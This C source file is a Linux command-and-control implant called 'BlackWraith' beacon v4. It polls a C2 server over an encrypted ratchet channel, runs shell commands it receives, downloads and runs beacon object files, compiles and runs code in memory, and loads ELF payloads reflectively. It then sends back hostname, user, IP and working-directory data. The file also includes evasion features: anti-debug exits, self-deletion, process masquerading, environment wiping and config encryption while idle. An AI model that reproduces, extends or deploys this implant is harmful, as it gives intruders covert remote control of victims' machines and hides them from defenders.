/*
 * beacon v4 - BlackWraith hardened variant.
 *
 * Keeps the BlackSandBeacon wire protocol, JSON config and ELF BOF loader, and
 * adds the BlackWraith execution substrate: in-process miniGCC/ld compilation
 * into sealed CVM resident slots, direct-syscall stealth primitives, W^X
 * reflective ELF loading, process hardening, optional masquerade/self-delete
 * and idle-state config sealing.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <ifaddrs.h>
#include <netinet/in.h>
#include <pwd.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "beacon_common.h"
#include "bw_io.h"
#include "bw_loader.h"
#include "bw_pipeline.h"
#include "bw_slot.h"
#include "bw_stealth.h"
#include "cJSON.h"
#include "lb2.h"

#ifndef BSB_BUILD_NONCE
#define BSB_BUILD_NONCE "0000000000000000"
#endif
const char bsb_build_nonce[] __attribute__((used)) = BSB_BUILD_NONCE;

#define BSB_OUTPUT_MAX (256 * 1024)
#define BSB_MAX_ARGS 16

static struct bw_slot g_slots[BW_MAX_SLOTS];
static volatile sig_atomic_t g_stop;
static int g_seal_enabled;
static int g_cfg_sealed;
static uint8_t g_cfg_nonce[8];

#ifndef LB2_SERVER_PUBKEY_HEX
#define LB2_SERVER_PUBKEY_HEX ""
#endif

static lb2_client_t g_lb2_client;
static lb2_session_keys_t g_lb2_keys;
static lb2_ratchet_t g_lb2_ratchet;
static int g_lb2_ready = 0;
static int g_lb2_frame_failures = 0;
static char g_lb2_session_id[256] = "";

static int bsb_hex_nibble(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

static int bsb_parse_server_pubkey(const char *hex, uint8_t out[32]) {
    if (!hex) return -1;
    const char *env = getenv("LZ2_SERVER_PUBKEY");
    if (env && env[0]) hex = env;
    if (!hex || strlen(hex) != 64) return -1;
    for (int i = 0; i < 32; ++i) {
        int hi = bsb_hex_nibble(hex[i * 2]);
        int lo = bsb_hex_nibble(hex[i * 2 + 1]);
        if (hi < 0 || lo < 0) return -1;
        out[i] = (uint8_t)((hi << 4) | lo);
    }
    return 0;
}

static void bsb_lb2_reset(void) {
    g_lb2_ready = 0;
    g_lb2_frame_failures = 0;
    g_lb2_session_id[0] = '\0';
    bsb_set_lazybeacon_session("");
    bw_scrub(&g_lb2_keys, sizeof(g_lb2_keys));
    bw_scrub(&g_lb2_ratchet, sizeof(g_lb2_ratchet));
    bw_scrub(&g_lb2_client, sizeof(g_lb2_client));
}

static int bsb_lb2_handshake(const bsb_config_t *cfg)
{
    char url[BSB_MAX_URL + 64];
    char sid_buf[256] = "";
    if (!cfg || !cfg->c2.url[0])
        return -1;
    uint8_t pinned[32];
    if (bsb_parse_server_pubkey(LB2_SERVER_PUBKEY_HEX, pinned) != 0)
        return -1;
    if (lb2_client_init(&g_lb2_client) != 0)
        return -1;
    const char *hello = NULL;
    size_t hello_len = 0;
    if (lb2_client_hello(&g_lb2_client, &hello, &hello_len) != 0 || !hello)
        return -1;
    snprintf(url, sizeof(url), "%s/api/beacon/handshake", cfg->c2.url);
    http_response_t resp = https_request_data(cfg, url, "POST", (const unsigned char *)hello, hello_len);
    if (!resp.data || resp.len == 0 || resp.status != 200)
    {
        free(resp.data);
        return -1;
    }
    const char *val = NULL;
    size_t vlen = 0;
    if (lb2_json_field(resp.data, resp.len, "reply_b64", &val, &vlen) != 0 || vlen == 0 || vlen > 20000)
    {
        free(resp.data);
        return -1;
    }
    char *reply_b64 = (char *)malloc(vlen + 1);
    if (!reply_b64)
    {
        free(resp.data);
        return -1;
    }
    memcpy(reply_b64, val, vlen);
    reply_b64[vlen] = '\0';
    val = NULL;
    vlen = 0;
    if (lb2_json_field(resp.data, resp.len, "session_id", &val, &vlen) != 0 || vlen == 0 || vlen >= sizeof(sid_buf) || !lb2_session_id_valid(val, vlen))
    {
        free(reply_b64);
        free(resp.data);
        return -1;
    }
    memcpy(sid_buf, val, vlen);
    sid_buf[vlen] = '\0';
    free(resp.data);
    int reply_len = 0;
    unsigned char *reply = base64_decode(reply_b64, &reply_len);
    free(reply_b64);
    if (!reply || reply_len <= 0)
    {
        free(reply);
        return -1;
    }
    int rc = lb2_client_finish(&g_lb2_client, (const char *)reply, (size_t)reply_len, pinned, &g_lb2_keys);
    free(reply);
    if (rc != 0) { bsb_lb2_reset(); return -1; }
    if (lb2_ratchet_for_session(&g_lb2_ratchet, &g_lb2_keys, 0) != 0) { bsb_lb2_reset(); return -1; }
    snprintf(g_lb2_session_id, sizeof(g_lb2_session_id), "%s", sid_buf);
    bsb_set_lazybeacon_session(g_lb2_session_id);
    g_lb2_frame_failures = 0;
    g_lb2_ready = 1;
    return 0;
}

static void on_signal(int sig)
{
    (void)sig;
    g_stop = 1;
}

static void cfg_seal(bsb_config_t *cfg)
{
    if (!g_seal_enabled || g_cfg_sealed)
        return;
    bw_seal_random_nonce(g_cfg_nonce);
    bw_seal((uint8_t *)cfg, sizeof(*cfg), g_cfg_nonce);
    g_cfg_sealed = 1;
}

static void cfg_unseal(bsb_config_t *cfg)
{
    if (!g_cfg_sealed)
        return;
    bw_seal((uint8_t *)cfg, sizeof(*cfg), g_cfg_nonce);
    bw_scrub(g_cfg_nonce, sizeof(g_cfg_nonce));
    g_cfg_sealed = 0;
}

static void sleep_sealed(bsb_config_t *cfg, int seconds)
{
    int wait_s = seconds < 1 ? 1 : seconds;
    cfg_seal(cfg);
    bw_sleep_ms((unsigned)wait_s * 1000U);
    cfg_unseal(cfg);
}

static void wipe_state(bsb_config_t *cfg)
{
    bw_slot_destroy_all(g_slots, BW_MAX_SLOTS);
    bw_scrub(cfg, sizeof(*cfg));
}

static int bsb_hex_decode(const char *hex, uint8_t **out, size_t *out_len)
{
    size_t len;
    uint8_t *buf;
    if (!hex || !out || !out_len)
        return -1;
    len = strlen(hex);
    if (len == 0 || (len & 1U))
        return -1;
    buf = malloc(len / 2);
    if (!buf)
        return -1;
    for (size_t i = 0; i < len / 2; i++)
    {
        int hi = -1, lo = -1;
        char a = hex[i * 2], b = hex[i * 2 + 1];
        if (a >= '0' && a <= '9')
            hi = a - '0';
        else if (a >= 'a' && a <= 'f')
            hi = a - 'a' + 10;
        else if (a >= 'A' && a <= 'F')
            hi = a - 'A' + 10;
        if (b >= '0' && b <= '9')
            lo = b - '0';
        else if (b >= 'a' && b <= 'f')
            lo = b - 'a' + 10;
        else if (b >= 'A' && b <= 'F')
            lo = b - 'A' + 10;
        if (hi < 0 || lo < 0)
        {
            free(buf);
            return -1;
        }
        buf[i] = (uint8_t)((hi << 4) | lo);
    }
    *out = buf;
    *out_len = len / 2;
    return 0;
}

static void report_result(const bsb_config_t *cfg, const char *command, const char *output,
                          const char *cmd_id)
{
    char hostname[256];
    gethostname(hostname, sizeof(hostname) - 1);
    struct passwd *pw = getpwuid(getuid());
    const char *user = pw ? pw->pw_name : "unknown";
    char *ips = get_local_ips();
    char *pwd = getcwd(NULL, 0);
    if (!pwd)
        pwd = strdup("/");

    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "output", output);
    cJSON_AddStringToObject(root, "client", cfg->c2.client_id);
    cJSON_AddStringToObject(root, "command", command);
    cJSON_AddStringToObject(root, "cmd_id", cmd_id ? cmd_id : "");
    cJSON_AddNumberToObject(root, "pid", (double)getpid());
    cJSON_AddStringToObject(root, "hostname", hostname);
    cJSON_AddStringToObject(root, "ips", ips);
    cJSON_AddStringToObject(root, "user", user);
    cJSON_AddStringToObject(root, "discovered_ips", "");
    cJSON_AddNullToObject(root, "result_portscan");
    cJSON_AddStringToObject(root, "result_pwd", pwd);

    char *json_str = cJSON_PrintUnformatted(root);
    cJSON_Delete(root);
    if (!json_str)
    {
        free(ips);
        free(pwd);
        return;
    }

    if (!g_lb2_ready && bsb_lb2_handshake(cfg) != 0)
    {
        free(json_str);
        free(ips);
        free(pwd);
        return;
    }
    size_t json_len = strlen(json_str);
    size_t sealed_cap = json_len + 256;
    unsigned char *sealed = (unsigned char *)malloc(sealed_cap);
    size_t sealed_len = 0;
    if (!sealed || lb2_ratchet_seal_frame(&g_lb2_ratchet, 0, (const uint8_t *)json_str, json_len,
                                          NULL, 0, sealed, sealed_cap, &sealed_len, NULL, NULL) != 0)
    {
        free(sealed);
        free(json_str);
        free(ips);
        free(pwd);
        return;
    }
    char report_url[BSB_MAX_URL + BSB_MAX_CLIENT_ID + 64];
    snprintf(report_url, sizeof(report_url), "%s/api/lazybeacon/report/%s", cfg->c2.url, cfg->c2.client_id);
    http_response_t llresp = https_request_data(cfg, report_url, "POST", sealed, sealed_len);
    if (llresp.status == 401 || llresp.status == 403)
        bsb_lb2_reset();
    free(llresp.data);
    free(sealed);
    free(json_str);
    free(ips);
    free(pwd);
}

static char *compile_message(const char *fmt, ...)
{
    char buf[BSB_OUTPUT_MAX];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    return strdup(buf);
}

static char *cvm_execute(const bsb_config_t *cfg, const uint8_t *src, size_t len)
{
    struct bw_compile comp;
    int64_t ret = 0;
    char err[256] = "";
    uint8_t *cvm;
    size_t cvm_len;
    int rc;
    if (!cfg->stealth.compile_in_memory)
        return strdup("compile_on_victim disabled in config");
    rc = bw_pipeline_compile(src, len, &comp);
    if (rc)
        return compile_message("compile failed rc=%d %s", rc, comp.err);
    cvm = comp.cvm;
    cvm_len = comp.cvm_len;
    comp.cvm = NULL;
    bw_compile_free(&comp);
    rc = bw_slot_load(g_slots, BW_MAX_SLOTS, "__exec", cvm, cvm_len, err, sizeof(err));
    bw_scrub(cvm, cvm_len);
    free(cvm);
    if (rc)
        return compile_message("load failed: %s", err);
    rc = bw_slot_call(g_slots, BW_MAX_SLOTS, "__exec", "entry", 0, NULL, &ret, err, sizeof(err));
    bw_slot_drop(g_slots, BW_MAX_SLOTS, "__exec");
    if (rc)
        return compile_message("exec failed: %s", err);
    return compile_message("executed ret=%lld", (long long)ret);
}

static char *cvm_load(const bsb_config_t *cfg, const char *slot, const uint8_t *src, size_t len)
{
    struct bw_compile comp;
    char err[256] = "";
    uint8_t *cvm;
    size_t cvm_len;
    int rc;
    if (!cfg->stealth.compile_in_memory)
        return strdup("compile_on_victim disabled in config");
    rc = bw_pipeline_compile(src, len, &comp);
    if (rc)
        return compile_message("compile failed rc=%d %s", rc, comp.err);
    cvm = comp.cvm;
    cvm_len = comp.cvm_len;
    comp.cvm = NULL;
    bw_compile_free(&comp);
    rc = bw_slot_load(g_slots, BW_MAX_SLOTS, slot, cvm, cvm_len, err, sizeof(err));
    bw_scrub(cvm, cvm_len);
    free(cvm);
    if (rc)
        return compile_message("load failed: %s", err);
    return compile_message("module %s resident", slot);
}

static char *cvm_call(const char *slot, const char *func, char *args_text)
{
    uint64_t vals[BSB_MAX_ARGS];
    int nargs = 0;
    char err[256] = "";
    int64_t ret = 0;
    char *save = NULL;
    char *tok;
    if (!func || !*func)
        return strdup("call failed: missing function");
    while (args_text && (tok = strtok_r(args_text, " ", &save)) && nargs < BSB_MAX_ARGS)
        vals[nargs++] = strtoull(tok, NULL, 0);
    if (bw_slot_call(g_slots, BW_MAX_SLOTS, slot, func, nargs, vals, &ret, err, sizeof(err)))
        return compile_message("call failed: %s", err);
    return compile_message("call %s ret=%lld", func, (long long)ret);
}

static char *cvm_list(void)
{
    char buf[4096];
    size_t used = 0;
    buf[0] = '\0';
    for (int i = 0; i < BW_MAX_SLOTS; i++)
    {
        if (!g_slots[i].used)
            continue;
        int n = snprintf(buf + used, sizeof(buf) - used, "slot %s image=%zu globals=%zu sealed=1\n",
                         g_slots[i].name, g_slots[i].sealed_len, g_slots[i].globals_size);
        if (n < 0 || (size_t)n >= sizeof(buf) - used)
            break;
        used += (size_t)n;
    }
    if (!used)
        return strdup("no resident slots");
    return strdup(buf);
}

struct elf_job {
    const uint8_t *data;
    size_t len;
};

static int elf_child(void *arg)
{
    struct elf_job *job = arg;
    int fd = bw_memfd_new("bw-elf");
    uintptr_t entry = 0, sp = 0;
    if (fd < 0 || bw_write_all(fd, job->data, job->len) != 0)
        return 3;
    if (bw_elf_load(fd, &entry, &sp) < 0)
        return 4;
    bw_elf_jump(entry, sp);
}

static char *run_elf_payload(const uint8_t *data, size_t len)
{
    int pfd[2];
    pid_t pid;
    int st = 0;
    char *out = calloc(1, 4096);
    size_t used = 0;
    struct elf_job job = {data, len};
    if (!out)
        return strdup("alloc failed");
    if (pipe(pfd) != 0)
    {
        free(out);
        return strdup("elf pipe failed");
    }
    pid = fork();
    if (pid == 0)
    {
        dup2(pfd[1], 1);
        dup2(pfd[1], 2);
        close(pfd[0]);
        close(pfd[1]);
        _exit(elf_child(&job) & 0xff);
    }
    close(pfd[1]);
    if (pid < 0)
    {
        close(pfd[0]);
        free(out);
        return strdup("elf fork failed");
    }
    for (;;)
    {
        char chunk[512];
        ssize_t n = read(pfd[0], chunk, sizeof(chunk));
        if (n <= 0)
            break;
        if (used + (size_t)n < 4095)
        {
            memcpy(out + used, chunk, (size_t)n);
            used += (size_t)n;
        }
    }
    close(pfd[0]);
    waitpid(pid, &st, 0);
    if (used == 0)
        snprintf(out, 4095, "elf exit=%d", WIFEXITED(st) ? WEXITSTATUS(st) : 128 + WTERMSIG(st));
    return out;
}

static char *recon_output(const bsb_config_t *cfg)
{
    struct utsname u;
    struct passwd *pw = getpwuid(getuid());
    char host[256] = "";
    char *ips = get_local_ips();
    char *out = calloc(1, 2048);
    if (!out)
    {
        free(ips);
        return strdup("");
    }
    gethostname(host, sizeof(host) - 1);
    if (uname(&u) != 0)
        memset(&u, 0, sizeof(u));
    snprintf(out, 2047,
             "{\"id\":\"%s\",\"pid\":%d,\"uid\":%d,\"user\":\"%s\",\"host\":\"%s\","
             "\"ips\":\"%s\",\"sys\":\"%s\",\"release\":\"%s\",\"machine\":\"%s\"}",
             cfg->c2.client_id, (int)getpid(), (int)getuid(), pw ? pw->pw_name : "?", host,
             ips ? ips : "", u.sysname, u.release, u.machine);
    free(ips);
    return out;
}

static char *execute_bof(const bsb_config_t *cfg, const char *command)
{
    char *payload = strdup(command + 4);
    char *p = payload;
    char *output = NULL;
    if (!p)
        return strdup("[!] alloc failed");
    while (*p == ' ')
        p++;
    char *space = strchr(p, ' ');
    char *bof_url;
    char *bof_args = "";
    int bof_arglen = 0;
    if (space)
    {
        *space = '\0';
        bof_url = p;
        bof_args = space + 1;
        if ((bof_args[0] == '"' || bof_args[0] == '\'') && bof_args[0] == bof_args[strlen(bof_args) - 1])
        {
            bof_args[strlen(bof_args) - 1] = '\0';
            bof_args++;
        }
        bof_arglen = strlen(bof_args);
    }
    else
    {
        bof_url = p;
    }
    size_t bof_size = 0;
    unsigned char *bof_data = download_bof(cfg, bof_url, &bof_size);
    if (!bof_data || bof_size == 0)
    {
        output = strdup("[!] Failed to download BOF");
    }
    else
    {
        int output_len = 0;
        output = run_bof_and_capture(bof_data, (uint32_t)bof_size, bof_args, bof_arglen, &output_len);
        free(bof_data);
    }
    free(payload);
    return output ? output : strdup("");
}

static char *execute_command(const bsb_config_t *cfg, const char *command)
{
    const char *cmd = command;
    int output_len = 0;
    char *output = NULL;

    if (strncmp(cmd, "bw:", 3) == 0)
        cmd += 3;
    if (strncmp(cmd, "bof:", 4) == 0)
        return execute_bof(cfg, cmd);
    if (strcmp(cmd, "recon") == 0)
        return recon_output(cfg);
    if (strcmp(cmd, "list") == 0)
        return cvm_list();
    if (strncmp(cmd, "execute ", 8) == 0)
    {
        uint8_t *src = NULL;
        size_t len = 0;
        if (bsb_hex_decode(cmd + 8, &src, &len) != 0)
            return strdup("bad hex");
        output = cvm_execute(cfg, src, len);
        bw_scrub(src, len);
        free(src);
        return output;
    }
    if (strncmp(cmd, "elf ", 4) == 0)
    {
        uint8_t *src = NULL;
        size_t len = 0;
        if (bsb_hex_decode(cmd + 4, &src, &len) != 0)
            return strdup("bad hex");
        output = run_elf_payload(src, len);
        bw_scrub(src, len);
        free(src);
        return output;
    }
    if (strncmp(cmd, "load ", 5) == 0 || strncmp(cmd, "unload ", 7) == 0 || strncmp(cmd, "call ", 5) == 0)
    {
        char *copy = strdup(cmd);
        char *save = NULL;
        char *op;
        char *a1;
        char *a2;
        if (!copy)
            return strdup("alloc failed");
        op = strtok_r(copy, " ", &save);
        a1 = strtok_r(NULL, " ", &save);
        a2 = op && (!strcmp(op, "load") || !strcmp(op, "call")) ? strtok_r(NULL, "", &save) : NULL;
        if (!op || !a1)
        {
            free(copy);
            return strdup("usage: load <slot> <hex> | call <slot> <fn> [args] | unload <slot>");
        }
        if (!strcmp(op, "load"))
        {
            uint8_t *src = NULL;
            size_t len = 0;
            if (!a2 || bsb_hex_decode(a2, &src, &len) != 0)
            {
                free(copy);
                return strdup("bad hex");
            }
            output = cvm_load(cfg, a1, src, len);
            bw_scrub(src, len);
            free(src);
        }
        else if (!strcmp(op, "call"))
        {
            char *fn = NULL;
            char *args = NULL;
            char *rest_save = NULL;
            if (a2)
            {
                fn = strtok_r(a2, " ", &rest_save);
                args = strtok_r(NULL, "", &rest_save);
            }
            output = cvm_call(a1, fn, args);
        }
        else
        {
            output = bw_slot_drop(g_slots, BW_MAX_SLOTS, a1) == 0 ? compile_message("unloaded %s", a1)
                                                                  : compile_message("no slot %s", a1);
        }
        free(copy);
        return output;
    }
    output = exec_cmd(command, &output_len);
    if (!output)
        output = strdup("Command failed or no output");
    if (!output)
        output = strdup("");
    return output;
}

int main(int argc, char **argv)
{
    bsb_config_t cfg;
    char cfg_err[512] = {0};

    if (bsb_config_load_default(&cfg, cfg_err, sizeof(cfg_err)) != 0)
    {
        fprintf(stderr, "config error: %s\n", cfg_err);
        return 1;
    }
    g_seal_enabled = cfg.stealth.seal_state;
    if (cfg.stealth.anti_debug && bw_traced())
    {
        wipe_state(&cfg);
        return 0;
    }
    bw_harden_process();
    bw_seal_init();
    if (cfg.stealth.self_delete)
        bw_self_delete();
    if (cfg.stealth.masq[0] != '\0')
        bw_masquerade(cfg.stealth.masq, argc > 0 ? argv[0] : NULL);
    if (cfg.stealth.wipe_env)
        bw_wipe_environ();
    signal(SIGPIPE, SIG_IGN);
    signal(SIGINT, on_signal);
    signal(SIGTERM, on_signal);
    srand((unsigned)time(NULL));

    if (bsb_output_init(cfg.bof.output_buffer_size) != 0)
    {
        wipe_state(&cfg);
        return 1;
    }

    bsb_backoff_t backoff;
    bsb_backoff_init(&backoff, cfg.backoff.base_seconds, cfg.backoff.max_seconds);

    char full_url[BSB_MAX_URL + BSB_MAX_URI + BSB_MAX_CLIENT_ID];
    snprintf(full_url, sizeof(full_url), "%s%s%s", cfg.c2.url, cfg.c2.uri, cfg.c2.client_id);

    (void)full_url;
    while (!g_stop)
    {
        if (cfg.stealth.anti_debug && bw_traced())
            break;
        if (!g_lb2_ready && bsb_lb2_handshake(&cfg) != 0)
        {
            sleep_sealed(&cfg, bsb_backoff_next(&backoff));
            continue;
        }
        char poll_url[BSB_MAX_URL + BSB_MAX_CLIENT_ID + 64];
        snprintf(poll_url, sizeof(poll_url), "%s/api/lazybeacon/poll/%s", cfg.c2.url, cfg.c2.client_id);
        http_response_t frame_resp = https_request(&cfg, poll_url, "GET", NULL);
        if (frame_resp.status == 401 || frame_resp.status == 403)
        {
            free(frame_resp.data);
            bsb_lb2_reset();
            sleep_sealed(&cfg, bsb_backoff_next(&backoff));
            continue;
        }
        if (frame_resp.status != 200 || !frame_resp.data ||
            frame_resp.len < LB2_RATCHET_FRAME_HEADER_BYTES + 12 + 16)
        {
            free(frame_resp.data);
            sleep_sealed(&cfg, bsb_backoff_next(&backoff));
            continue;
        }
        size_t plain_cap = frame_resp.len + 1;
        char *plaintext = (char *)malloc(plain_cap);
        size_t plain_len = 0;
        int opened = plaintext ? lb2_ratchet_open_frame(&g_lb2_ratchet, 1,
                                          (const uint8_t *)frame_resp.data,
                                          frame_resp.len, NULL, 0,
                                          (uint8_t *)plaintext, plain_cap, &plain_len) : -1;
        free(frame_resp.data);
        if (opened != 0)
        {
            free(plaintext);
            g_lb2_frame_failures++;
            if (g_lb2_frame_failures >= 5)
                bsb_lb2_reset();
            sleep_sealed(&cfg, bsb_backoff_next(&backoff));
            continue;
        }
        g_lb2_frame_failures = 0;
        plaintext[plain_len] = '\0';
        if (plain_len == 0)
        {
            free(plaintext);
            bsb_backoff_reset(&backoff);
            sleep_sealed(&cfg, bsb_config_sleep_seconds(&cfg));
            continue;
        }
        bsb_backoff_reset(&backoff);
        char *cmd_id = NULL;
        char *command = bsb_command_unwrap(plaintext, &cmd_id);
        if (bsb_command_id_seen(cmd_id))
        {
            report_result(&cfg, command, "(duplicate delivery ignored)", cmd_id);
        }
        else
        {
            bsb_command_id_remember(cmd_id);
            char *output = execute_command(&cfg, command);
            report_result(&cfg, command, output, cmd_id);
            free(output);
        }
        free(command);
        free(cmd_id);
        free(plaintext);
        if (g_stop)
            break;
        sleep_sealed(&cfg, bsb_config_sleep_seconds(&cfg));
    }

    bsb_output_cleanup();
    wipe_state(&cfg);
    return 0;
}
